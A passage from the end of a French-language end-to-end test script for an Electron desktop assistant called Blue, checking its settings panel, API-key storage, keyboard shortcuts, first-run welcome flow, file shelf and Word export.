      await section('sons'); const lSons = await lignes();
      await section('general'); const lGen = await lignes();
      chk(avecPanneau && ['ia', 'dossiers', 'raccourcis'].every(s => sections.includes(s)) && sections.indexOf('ia') < sections.indexOf('dossiers') && sections.indexOf('dossiers') < sections.indexOf('raccourcis')
        && ['ia-discussion', 'ia-cle', 'ia-pilote', 'ia-fond', 'ia-masque', 'ia-envoi'].every(x => lIA.includes(x)) && !!discussion.trim() && !/Illisible/.test(discussion)
        && ['dossiers-permis', 'applications', 'sites', 'blue-json'].every(x => lD.includes(x)) && permis.some(t => /Documents/.test(t))
        && ['touche-blue', 'touche-oui', 'touche-non'].every(x => lR.includes(x)) && touches.slice(0, 3).join('|') === 'Ctrl+Alt+B|Ctrl+Alt+O|Ctrl+Alt+N'
        && ['ecrans', 'ecran-souris', 'plein-ecran', 'sous-fenetre'].every(x => lIle.includes(x)) && ['prevenir', 'journee', 'mode-reunion', 'reunions'].every(x => lSons.includes(x)) && lGen.includes('demarrage'),
        'le panneau des réglages, côté bureau : « IA et confidentialité » (la discussion, coller une clé, le pilotage, ce qui part), « Accès » (dossiers, applications, sites), « Raccourcis » (Ctrl+Alt+B, O, N), et ses lignes dans L\'île et la bande, Sons et notifications, Général',
        { avecPanneau, sections, lIA, discussion, lD, permis, lR, touches, lIle, lSons, lGen });

      /* (2) une bascule écrit blue.json, et main la relit ; un choix aussi */
      await section('ile');
      const pe0 = (await page.evaluate(() => window.bureau.reglages.lire()).catch(() => ({}))).pleinEcran;
      await cliquerDans(ligne('plein-ecran'), '.blue-pn-bascule'); await attendre(1200);
      const pe1 = lu().pleinEcran, peMain = (await page.evaluate(() => window.bureau.reglages.lire()).catch(() => ({}))).pleinEcran, peVu = await page.evaluate(s => (document.querySelector(s + ' .blue-pn-bascule') || { getAttribute: () => null }).getAttribute('aria-checked'), ligne('plein-ecran')).catch(() => null);
      await section('sons');
      await cliquerDans(ligne('prevenir'), '[data-v="15"]'); await attendre(1200);
      const pv = lu().prevenir, pvMain = (await page.evaluate(() => window.bureau.reglages.lire()).catch(() => ({}))).prevenir;
      chk(pe0 === true && pe1 === false && peMain === false && peVu === 'false' && pv === 15 && pvMain === 15,
        'une bascule du panneau (« Me cacher devant un plein écran ») écrit blue.json, et le processus principal la relit ; un choix (« Vous prévenir », 15 min) aussi', { pe0, pe1, peMain, peVu, pv, pvMain });
      reglage();

      /* (3) une clé collée : essayée par main (en essai, sa réponse simulée), rangée dans ~/.blue/ia.cle du HOME d'essai ;
         jamais dans la page (ni son HTML, ni son stockage) ni dans blue.json ; une clé refusée n'est pas rangée */
      await section('ia');
      const cleP = 'nvapi-essaiPanneau' + Math.random().toString(36).slice(2, 10) + 'Kx7Qw2Lm9Zt4';
      await coller('ia-cle', cleP); await attendreMessage('ia-cle');
      const mCle = await message('ia-cle'), fichierCle = cleLue();
      const dansPage = await page.evaluate(c => { const s = JSON.stringify(Object.assign({}, localStorage)) + JSON.stringify(Object.assign({}, sessionStorage)) + document.documentElement.outerHTML; return s.includes(c) || [...document.querySelectorAll('input')].some(i => i.value.includes(c)); }, cleP).catch(() => true);
      await app.evaluate(() => { global.blueEtat.essaiCle = { ok: false, code: 401 }; });
      const cleRefusee = 'nvapi-refusee' + Math.random().toString(36).slice(2, 10) + 'Pq8Rs5Tu1Vw6';
      await coller('ia-cle', cleRefusee); await page.waitForFunction(s => /refuse/.test((document.querySelector(s + ' .blue-pn-m') || {}).textContent || ''), ligne('ia-cle'), { timeout: 8000, polling: 100 }).catch(() => {});
      const mRefus = await message('ia-cle'), fichierCle2 = cleLue() || '';
      await app.evaluate(() => { delete global.blueEtat.essaiCle; });
      chk(/^Clé NVIDIA : elle répond en 0,6 s\. Rangée sur cet ordinateur\./.test(mCle) && (fichierCle || '').split(/\r?\n/)[0] === cleP && !brut().includes(cleP) && !dansPage
        && /le service refuse cette clé/.test(mRefus) && !fichierCle2.includes(cleRefusee),
        'une clé collée dans le panneau : essayée, rangée dans .blue/ia.cle du dossier personnel (celui de l\'essai), jamais dans la page ni dans blue.json ; une clé que le service refuse n\'est pas rangée', { mCle, fichier: fichierCle ? 'écrit' : null, dansPage, mRefus });
      sansCles();

      /* (4) un raccourci changé est réenregistré par main ; pris par une autre application, ou par un autre raccourci de Blue,
         il est dit et l'ancien reste */
      await section('raccourcis');
      const capter = async (id, init) => {
        await cliquerDans(ligne(id), '.blue-pn-touche'); await attendre(250);
        await page.evaluate(i => window.dispatchEvent(new KeyboardEvent('keydown', Object.assign({ bubbles: true, cancelable: true }, i))), init).catch(() => {});
        await attendre(1200);
        return page.evaluate(s => (document.querySelector(s + ' .blue-pn-touche') || {}).textContent || '', ligne(id)).catch(() => '');
      };
      const tB = await capter('touche-blue', { key: 'k', code: 'KeyK', ctrlKey: true, altKey: true });
      const enB = await app.evaluate(() => Object.assign({}, global.blueEtat.touches || {})), jB = lu().raccourci;
      await app.evaluate(() => { global.blueEtat.touchesAilleurs = ['Ctrl+Alt+J']; });
      const tOui = await capter('touche-oui', { key: 'j', code: 'KeyJ', ctrlKey: true, altKey: true }), mOui = await message('touche-oui');
      const tNon = await capter('touche-non', { key: 'k', code: 'KeyK', ctrlKey: true, altKey: true }), mNon = await message('touche-non');
      const enB2 = await app.evaluate(() => Object.assign({}, global.blueEtat.touches || {})), jB2 = lu();
      await capture('panneau-raccourcis');
      /* la ligne de la voix (celle de VOIX) dit ses conflits de la même façon */
      const voixB = await page.evaluate(async () => { const r = window.blueBureau && window.blueBureau.reglageVoix; if (!r) return null; try { return await r.ecrire('Ctrl+Alt+K'); } catch (e) { return { erreur: String(e.message || e) }; } }).catch(() => null);
      const voixA = await page.evaluate(async () => { const r = window.blueBureau && window.blueBureau.reglageVoix; if (!r) return null; try { return await r.ecrire('Ctrl+Alt+J'); } catch (e) { return { erreur: String(e.message || e) }; } }).catch(() => null);
      chk(!!voixB && voixB.ok === false && voixB.conflit === 'Déjà pris par « Ouvrir Blue ».' && !!voixA && voixA.ok === false && voixA.conflit === 'Une autre application l\'utilise déjà.',
        'la ligne « Parler avec Blue » dit ses conflits comme les autres raccourcis : « Déjà pris par « Ouvrir Blue ». », « Une autre application l\'utilise déjà. »', { voixB, voixA });
      await app.evaluate(() => { delete global.blueEtat.touchesAilleurs; });
      chk(tB === 'Ctrl+Alt+K' && enB.blue === 'Ctrl+Alt+K' && jB === 'Ctrl+Alt+K' && tOui === 'Ctrl+Alt+O' && /^Une autre application l'utilise déjà\.$/.test(mOui) && tNon === 'Ctrl+Alt+N' && /^Déjà pris par « Ouvrir Blue »\.$/.test(mNon)
        && enB2.oui === 'CommandOrControl+Alt+O' && enB2.non === 'CommandOrControl+Alt+N' && !(jB2.touches && (jB2.touches.oui || jB2.touches.non)),
        'un raccourci changé dans le panneau (Ctrl+Alt+K pour ouvrir Blue) est réenregistré par le processus principal et écrit dans blue.json ; pris par une autre application ou par un autre raccourci de Blue, il est dit, et l\'ancien reste', { tB, enB, jB, tOui, mOui, tNon, mNon, enB2, touches: jB2.touches });
      reglage();

      /* (5) les écrans viennent du processus principal, dessinés à leur place ; un clic choisit celui où il vit */
      const W = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().workArea);
      await app.evaluate((e, w) => { global.blueEtat.ecrans = [{ id: 1, label: '', bounds: w, workArea: w, primary: true }, { id: 2, label: 'DELL Essai', bounds: { x: w.x + w.width, y: 0, width: 3840, height: 2160 }, workArea: { x: w.x + w.width, y: 0, width: 3840, height: 2160 } }]; }, W);
      await section('ile');
      /* (08/12/2026) la liste vient du processus principal, sans attendre : sur un poste chargé, elle n'était pas encore dessinée */
      await page.waitForFunction(s => document.querySelectorAll(s + ' .blue-pn-ecran').length >= 2, ligne('ecrans'), { polling: 100, timeout: 5000 }).catch(() => {});
      const ecrans = await page.evaluate(s => [...document.querySelectorAll(s + ' .blue-pn-ecran')].map(b => ({ t: b.textContent, x: parseFloat(b.style.left), l: parseFloat(b.style.width), choisi: b.getAttribute('aria-checked') })), ligne('ecrans')).catch(() => []);
      await capture('panneau-ile-ecrans');
      await page.evaluate(s => { const b = [...document.querySelectorAll(s + ' .blue-pn-ecran')].find(x => /DELL/.test(x.textContent)); if (b) b.click(); }, ligne('ecrans')).catch(() => {});
      await attendre(1200);
      const ecranJ = lu().ecran;
      await page.evaluate(() => window.bureau.reglages.changer('ecran', 'principal')).catch(() => {});
      await app.evaluate(() => { delete global.blueEtat.ecrans; }); reglage(); await attendre(800);
      chk(ecrans.length === 2 && /^Écran 1 · principal$/.test(ecrans[0].t) && /^DELL Essai$/.test(ecrans[1].t) && ecrans[1].x > ecrans[0].x && ecrans[1].l > ecrans[0].l && ecrans[0].choisi === 'true' && ecranJ === 'DELL Essai',
        'les écrans du panneau viennent du processus principal, dessinés à leur place relative ; un clic choisit celui où Blue vit (écrit dans blue.json)', { ecrans, ecranJ });
      await page.evaluate(() => window.blue.panneau(false)).catch(() => {}); await attendre(400);

      /* (6) la bienvenue dans l'île (03/12/2026, « je valide La bienvenue dans l'île ») : au premier lancement, une
         conversation dans l'île (pas le panneau) ; une clé collée dans le champ va dans ~/.blue/ia.cle du HOME d'essai, jamais
         vers l'IA, jamais en clair dans le fil ; la carte des dossiers n'écrit blue.json qu'à « Confirmer » ; puis le démarrage
         et la fin ; « Plus tard » arrête ; « reprends la bienvenue » et « Revoir la bienvenue » la relancent */
      reglage({ ia: null }); sansCles();
      fs.mkdirSync(path.join(tmp, 'Downloads'), { recursive: true }); fs.mkdirSync(path.join(tmp, 'Bureau'), { recursive: true });
      const derniere = () => page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? { t: ((r.querySelector('.blue-txt') || {}).textContent || '').trim(), g: [...r.querySelectorAll('.blue-go')].map(b => [b.textContent.replace(/\s*›\s*$/, ''), b.dataset.demander || b.dataset.href || '']), carte: [...r.querySelectorAll('.blue-carte .blue-coche')].map(l => [l.textContent.trim(), !!(l.querySelector('input') || {}).checked]) } : null; }).catch(() => null);
      const attendreRep = (re, n) => page.waitForFunction(([s, n]) => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => new RegExp(s).test(((x.querySelector('.blue-txt') || {}).textContent || '').trim())) && !window.blue.ile.engine.parle, [re.source, n], { timeout: 15000, polling: 150 }).catch(() => {});
      const nReps = () => page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length).catch(() => 0);
      const geste = lb => page.evaluate(lb => { const b = [...document.querySelectorAll('#blueIle .blue-rep .blue-go')].filter(x => x.textContent.replace(/\s*›\s*$/, '') === lb).pop(); if (b) b.click(); return !!b; }, lb).catch(() => false);
      try { fs.unlinkSync(path.join(donnees, 'accueilli')); } catch (e) { }
      await page.evaluate(() => { window.blue.etats.pinned = true; }).catch(() => {});
      let n0 = await nReps();
      const premierB = await page.evaluate(() => window.blueBureau.accueil()).catch(() => null);
      await attendreRep(/^Bonjour, je suis Blue\. Je vous aide/, n0); await attendre(600);
      await page.evaluate(() => window.blue.ouvrir()).catch(() => {}); await attendre(700);
      const debutB = await derniere(), panneauB = await ouvert();
      await capture('bienvenue-1-premier-mot', '#blueIle');
      n0 = await nReps(); const cG = await geste('Commencer');
      await attendreRep(/^D'abord, une IA/, n0); await attendre(500);
      const titreB = await page.evaluate(() => ((document.querySelector('#blueIle .blue-titre-fil') || {}).textContent || '').trim()).catch(() => '');
      const iaB = await derniere(), indiceB = await page.evaluate(() => typeof window.blue.indice === 'function' ? (document.getElementById('blueQ') || {}).placeholder || '' : null).catch(() => null);
      await capture('bienvenue-1b-ia', '#blueIle');
      const nIB = recus.length, json0 = brut();
      const cleB = 'nvapi-essaiIle' + Math.random().toString(36).slice(2, 10) + 'Wq4Er7Ty1Ui3';
      n0 = await nReps(); await page.fill('#blueQ', cleB).catch(() => {}); await page.press('#blueQ', 'Enter').catch(() => {});
      await attendreRep(/C'est réglé\. Quels dossiers puis-je lire et ranger pour vous \?$/, n0); await attendre(700);
      const cleRangee = cleLue() || '', dossiersB = await derniere(), json1 = brut();
      const enClair = await page.evaluate(c => document.documentElement.outerHTML.includes(c) || JSON.stringify(Object.assign({}, localStorage)).includes(c) || JSON.stringify(Object.assign({}, sessionStorage)).includes(c), cleB).catch(() => true);
      await capture('bienvenue-2-dossiers', '#blueIle');
      /* « Téléchargements » coché en plus, puis « Confirmer » */
      await page.evaluate(() => { const l = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-coche')].find(x => /Téléchargements/.test(x.textContent)); const i = l && l.querySelector('input'); if (i && !i.checked) i.click(); }).catch(() => {});
      n0 = await nReps(); await confirmer();
      await attendreRep(/^Je me lance avec (?:Windows|macOS|votre session) \?$/, n0); await attendre(500);
      const racB = lu().racines || [], demB = await derniere(), demAvant = lu().demarrage;
      await capture('bienvenue-3-demarrage', '#blueIle');
      n0 = await nReps(); await confirmer();
      await attendreRep(/^C'est prêt\. Le reste quand vous voulez :$/, n0); await attendre(500);
      const finB = await derniere(), demApres = lu().demarrage;
      await capture('bienvenue-4-fin', '#blueIle');
      const persoB = await geste('Personnaliser'); await attendre(800);
      const surApparence = await page.evaluate(() => { const b = document.querySelector('.blue-pn-sections [aria-selected="true"]'), v = document.querySelector('.blue-voile-p'); return !!b && !!v && !v.hidden ? b.dataset.section : null; }).catch(() => null);
      await page.evaluate(() => window.blue.panneau(false)).catch(() => {}); await attendre(300);
      chk(premierB === true && !!debutB && debutB.t === 'Bonjour, je suis Blue. Je vous aide sur cet ordinateur : vos fichiers, vos applications, vos rendez-vous. Pour bien commencer, trois questions.' && debutB.g.map(g => g[0]).join('|') === 'Commencer|Plus tard' && !panneauB
        && cG && !!iaB && /^D'abord, une IA, pour comprendre vos demandes même dites autrement\. Collez votre clé dans le champ : je la teste, et elle reste sur cet ordinateur\.$/.test(iaB.t) && iaB.g.map(g => g[0]).join('|') === 'Sans IA' && (indiceB === null || indiceB === 'Collez une clé…'),
        'la bienvenue s\'ouvre dans l\'île, pas dans le panneau : son premier mot, « Commencer » et « Plus tard » ; puis la question de l\'IA, « Sans IA », le champ qui attend une clé', { premierB, debutB, panneauB, iaB, indiceB });
      chk(titreB === 'Bienvenue', 'la discussion de la bienvenue s\'appelle « Bienvenue » (et non « Commencer », son premier message)', { titreB });
      chk(cleRangee.split(/\r?\n/)[0] === cleB && !json1.includes(cleB) && json1 === json0 && recus.length === nIB && !!dossiersB && /^NVIDIA répond, en 0,6 s\. C'est réglé\. Quels dossiers puis-je lire et ranger pour vous \?$/.test(dossiersB.t),
        'une clé collée dans le champ pendant la bienvenue : essayée et rangée dans .blue/ia.cle du dossier personnel (celui de l\'essai), ni dans blue.json ni vers l\'IA ; Blue dit qui répond et en combien', { cleRangee: cleRangee ? 'écrite' : null, json1: json1 === json0, envois: recus.length - nIB, dossiersB });
      chk(cleRangee.split(/\r?\n/)[0] === cleB && !enClair, 'la clé collée n\'est jamais en clair dans le fil (la bulle de la personne la montre masquée), ni dans ce que la page garde', { enClair });
      const tele = path.join(tmp, 'Downloads');
      chk(!!dossiersB && dossiersB.carte.map(x => x[0] + ':' + x[1]).join('|') === 'Documents:true|Bureau:false|Téléchargements:false' && racB.includes(tele)
        && !!demB && demB.carte.map(x => x[0] + ':' + x[1]).join('|') === 'Lancer Blue au démarrage:true' && !demAvant && demApres === true
        && !!finB && finB.g.map(g => g[0] + ':' + g[1]).join('|') === 'Personnaliser:reglages:apparence|Relier:Relie mon navigateur' && persoB && surApparence === 'apparence',
        'la carte des dossiers usuels (ceux déjà permis cochés) n\'écrit blue.json qu\'à « Confirmer » ; puis la carte du démarrage, de même ; puis « C\'est prêt », « Personnaliser » (le panneau, sur Apparence) et « Relier le navigateur »',
        { carte: dossiersB && dossiersB.carte, racB, demB: demB && demB.carte, demAvant, demApres, finB, surApparence });
      sansCles(); reglage({ ia: null });
      /* « Revoir la bienvenue » (les réglages) et « reprends la bienvenue » la relancent ; « Plus tard » arrête tout */
      await section('general');
      n0 = await nReps(); await cliquerDans(ligne('bienvenue'), '.blue-pn-btn');
      await attendreRep(/^Bonjour, je suis Blue\. Je vous aide/, n0); await attendre(500);
      const revoir = await derniere(), fermeRevoir = !(await ouvert());
      n0 = await nReps(); await geste('Commencer'); await attendreRep(/^D'abord, une IA/, n0); await attendre(400);
      const plusTard = await dire('Plus tard'), apres = await dire('Sans IA');
      const repris = await dire('Reprends la bienvenue'), reprisG = await derniere();
      const plusTard2 = await dire('Plus tard');
      chk(!!revoir && /^Bonjour, je suis Blue\./.test(revoir.t) && fermeRevoir && /^D'accord\. Dites « reprends la bienvenue » quand vous voulez\.$/.test(plusTard.trim()) && !/Quels dossiers/.test(apres)
        && /^Bonjour, je suis Blue\. Je vous aide/.test(repris) && !!reprisG && reprisG.g.map(g => g[0]).join('|') === 'Commencer|Plus tard' && /reprends la bienvenue/.test(plusTard2) && recus.length === nIB,
        '« Revoir la bienvenue » (les réglages) et « reprends la bienvenue » la relancent ; « Plus tard » l\'arrête, et « Sans IA » ne la reprend pas ; rien ne part', { revoir, fermeRevoir, plusTard, apres: apres.slice(0, 120), repris: repris.slice(0, 80), reprisG, plusTard2 });
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }).catch(() => {}); await attendre(300);
      reglage(); sansCles(); fs.writeFileSync(path.join(donnees, 'accueilli'), 'essai');

      /* (7) l'étagère, sobre : des pièces jointes (son type, son poids, son dossier en gris ; un clic l'ouvre ; le reste dans
         « … »), plus de rangée de boutons ; un geste du menu demande sa phrase, sa carte suit */
      const dehorsS = path.join(tmp, 'Etagere-sobre'); fs.mkdirSync(dehorsS, { recursive: true });
      fs.writeFileSync(path.join(dehorsS, 'facture-sobre.pdf'), '%PDF-1.4 essai'); fs.writeFileSync(path.join(docs, 'compte-sobre.md'), '# Compte rendu\n');
      fs.writeFileSync(path.join(donnees, 'etagere.json'), JSON.stringify([{ n: 92, chemin: path.join(docs, 'compte-sobre.md'), t: Date.now() }, { n: 91, chemin: path.join(dehorsS, 'facture-sobre.pdf'), t: Date.now() - 60000 }]));
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(600);
      await dire('Mon étagère'); const listeS = await page.evaluate(() => (([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelector('.blue-txt') || {}).textContent || '').catch(() => '');
      const pjS = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); if (!r) return null; return { pj: [...r.querySelectorAll('.blue-fichiers .blue-fichier')].map(p => ({ nom: p.dataset.nom, type: p.dataset.type, detail: (p.querySelector('small') || {}).textContent || '', plus: !!p.querySelector('.blue-fichier-plus'), ouvre: !!p.querySelector('button.blue-fichier-o') })), gestes: [...r.querySelectorAll('.blue-go, .blue-go-l')].length, dansTexte: !!r.querySelector('.blue-txt .blue-fichiers') }; }).catch(() => null);
      await capture('etagere', '#blueIle');
      const nO = await app.evaluate(() => global.blueEtat.ouverts.length);
      await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelector('.blue-fichier[data-nom="compte-sobre.md"] button.blue-fichier-o'); if (b) b.click(); }).catch(() => {}); await attendre(900);
      const ouvS = await app.evaluate((e, n) => global.blueEtat.ouverts.slice(n), nO);
      const menuDe = async nom => { await page.evaluate(n => { const b = [...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelector('.blue-fichier[data-nom="' + n + '"] .blue-fichier-plus'); if (b) b.click(); }, nom).catch(() => {}); await attendre(400); return page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-fichier-menu [role="menuitem"]')].map(b => b.textContent.trim())).catch(() => []); };
      const menuF = await menuDe('facture-sobre.pdf'); await page.keyboard.press('Escape').catch(() => {}); await attendre(300);
      const menuM = await menuDe('compte-sobre.md');
      await capture('etagere-menu', '#blueIle');
      const nRep = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-fichier-menu [role="menuitem"]')].find(x => /Envoyer/.test(x.textContent)); if (b) b.click(); }).catch(() => {});
      await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, nRep, { timeout: 10000, polling: 100 }).catch(() => {}); await attendre(900);
      const carteS = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '').catch(() => '');
      await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (b) b.click(); }).catch(() => {}); await attendre(700);
      fs.writeFileSync(path.join(donnees, 'etagere.json'), '[]');
      const pjOk = !!pjS && pjS.pj.length === 2 && pjS.pj[0].nom === 'compte-sobre.md' && pjS.pj[0].type === 'texte' && /^Texte · \d+ o · Documents$/.test(pjS.pj[0].detail) && pjS.pj[1].nom === 'facture-sobre.pdf' && pjS.pj[1].type === 'pdf' && /^PDF · \d+ o · Etagere-sobre$/.test(pjS.pj[1].detail) && pjS.pj.every(p => p.plus && p.ouvre);
      chk(/^Sur l'étagère, le plus récent d'abord \(2 fichiers\)\.$/.test(listeS.trim()) && pjOk && pjS.gestes === 0 && !pjS.dansTexte && ouvS.some(p => /compte-sobre\.md$/.test(p))
        && menuF.join('|') === 'Ranger' && menuM.join('|') === 'En PDF|Envoyer' && /J'ouvre votre messagerie sur ce message/.test(carteS) && /compte-sobre\.md/.test(carteS),
        'l\'étagère, sobre : des pièces jointes (le type, le poids, le dossier en gris), sans rangée de boutons ; un clic ouvre le fichier ; dans « … », En PDF et Envoyer pour un fichier d\'un dossier permis, Ranger pour un autre ; « Envoyer » demande sa phrase, sa carte suit',
        { listeS, pjS, ouvS, menuF, menuM, carteS: carteS.slice(0, 160) });

      /* (8) « Exporter en Word » dans l'historique : la carte de l'outil des documents, rien avant « Créer » ; puis un Word dans
         Documents, montré en pièce jointe ; rien ne part */
      await dire('Quelle heure est-il ?');
      const nIX = recus.length, docxAvant = fs.readdirSync(docs).filter(n => /\.docx$/i.test(n));
      await section('discussions');
      /* la discussion du dessus : son menu « … » (ou, avant, la discussion lue en entier), où « Exporter » attend */
      await page.evaluate(() => { const b = document.querySelector('.blue-pn-page [data-hist] [data-hpa="menu"]') || document.querySelector('.blue-pn-page .blue-hp-item'); if (b) b.click(); }).catch(() => {}); await attendre(700);
      const boutonX = await page.evaluate(() => !!document.querySelector('.blue-pn-page [data-hpa="exporter"]')).catch(() => false);
      await capture('historique-exporter');
      const nRX = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await page.evaluate(() => { const b = document.querySelector('.blue-pn-page [data-hpa="exporter"]'); if (b) b.click(); }).catch(() => {});
      await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !!document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]'), nRX, { timeout: 10000, polling: 100 }).catch(() => {});
      await attendre(800);
      const carteX = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '').catch(() => ''), fermeX = !(await ouvert());
      const docxCarte = fs.readdirSync(docs).filter(n => /\.docx$/i.test(n) && !docxAvant.includes(n));
      const faitX = await confirmer();
      const docxApres = fs.readdirSync(docs).filter(n => /\.docx$/i.test(n) && !docxAvant.includes(n));
      let pk = false, motX = false;
      try {
        const b = fs.readFileSync(path.join(docs, docxApres[0])); pk = b.readUInt32LE(0) === 0x04034b50;
        /* le texte du document (word/document.xml, dans l'archive) : la question de la discussion y est */
        for (let i = 0; i + 30 < b.length;) { if (b.readUInt32LE(i) !== 0x04034b50) break; const m = b.readUInt16LE(i + 8), t = b.readUInt32LE(i + 18), ln = b.readUInt16LE(i + 26), lx = b.readUInt16LE(i + 28), nom = b.slice(i + 30, i + 30 + ln).toString(), d = b.slice(i + 30 + ln + lx, i + 30 + ln + lx + t); if (nom === 'word/document.xml') motX = /Quelle heure est-il/.test((m === 8 ? require('zlib').inflateRawSync(d) : d).toString('utf8')); i += 30 + ln + lx + t; }
      } catch (e) { }
      const pjX = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? [...r.querySelectorAll('.blue-fichier')].map(p => p.dataset.nom) : []; }).catch(() => []);
      chk(boutonX && fermeX && /^Je mets cette discussion en Word dans Documents \?/.test(carteX) && !docxCarte.length && docxApres.length === 1 && pk && motX && /^C'est fait : la discussion est dans « .+\.docx », dans Documents\./.test(faitX) && pjX.includes(docxApres[0]) && recus.length === nIX,
        '« Exporter en Word » dans l\'historique : le panneau se ferme sur la carte de l\'outil des documents, rien n\'est écrit avant « Créer » ; puis un Word de la discussion dans Documents, en pièce jointe ; rien ne part', { boutonX, fermeX, carteX: carteX.slice(0, 160), docxCarte, docxApres, pk, motX, faitX, pjX });
      try { docxApres.forEach(n => fs.unlinkSync(path.join(docs, n))); } catch (e) { }

      /* (9) « Réglages » dans le menu de l'icône ouvre le panneau (sur la section demandée) */
      const viaIcone = await app.evaluate(() => typeof global.blueEtat.ouvrirReglages === 'function' && global.blueEtat.ouvrirReglages('raccourcis'));
      await page.waitForFunction(() => { const b = document.querySelector('.blue-pn-sections [aria-selected="true"]'), v = document.querySelector('.blue-voile-p'); return !!b && b.dataset.section === 'raccourcis' && !!v && !v.hidden; }, null, { timeout: 6000, polling: 100 }).catch(() => {});
      const surR = await page.evaluate(() => { const b = document.querySelector('.blue-pn-sections [aria-selected="true"]'); return b ? b.dataset.section : null; }).catch(() => null);
      await page.evaluate(() => window.blue.panneau(false)).catch(() => {}); await attendre(300);
      chk(viaIcone === true && surR === 'raccourcis', '« Réglages » dans le menu de l\'icône ouvre le panneau des réglages', { viaIcone, surR });
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }).catch(() => {}); await attendre(400);
      reglage(); sansCles();
    }
    console.log('erreurs :', errs);
    chk(!errs.length, 'aucune erreur de script', errs);
  } catch (e) {
    erreurFatale = true;
    throw e;
  } finally {
    if (ONLY_0A2 || ONLY_0A3 || ONLY_0B || ONLY_1A || ONLY_1B || ONLY_1C) {
      const ferme = app.close().catch(() => {});
      await Promise.race([ferme, new Promise(resolve => setTimeout(resolve, 3000))]);
      try { app.process().kill(); } catch (e) { }
    } else await app.close();
    faux.close(); fauxClaude.close(); fauxMicrosoft.close(); try { fs.rmSync(tmp, { recursive: true, force: true }); } catch (e) { }
    /* Le mode ciblé retourne depuis le bloc try : terminer après avoir fermé Electron et les faux serveurs. */
    if ((ONLY_0A2 || ONLY_0A3 || ONLY_0B || ONLY_1A || ONLY_1B || ONLY_1C) && !erreurFatale) process.exit(ko ? 1 : 0);
  }
  console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
  process.exit(ko ? 1 : 0);
})().catch(e => { console.error('FATAL', e.message); process.exit(1); });
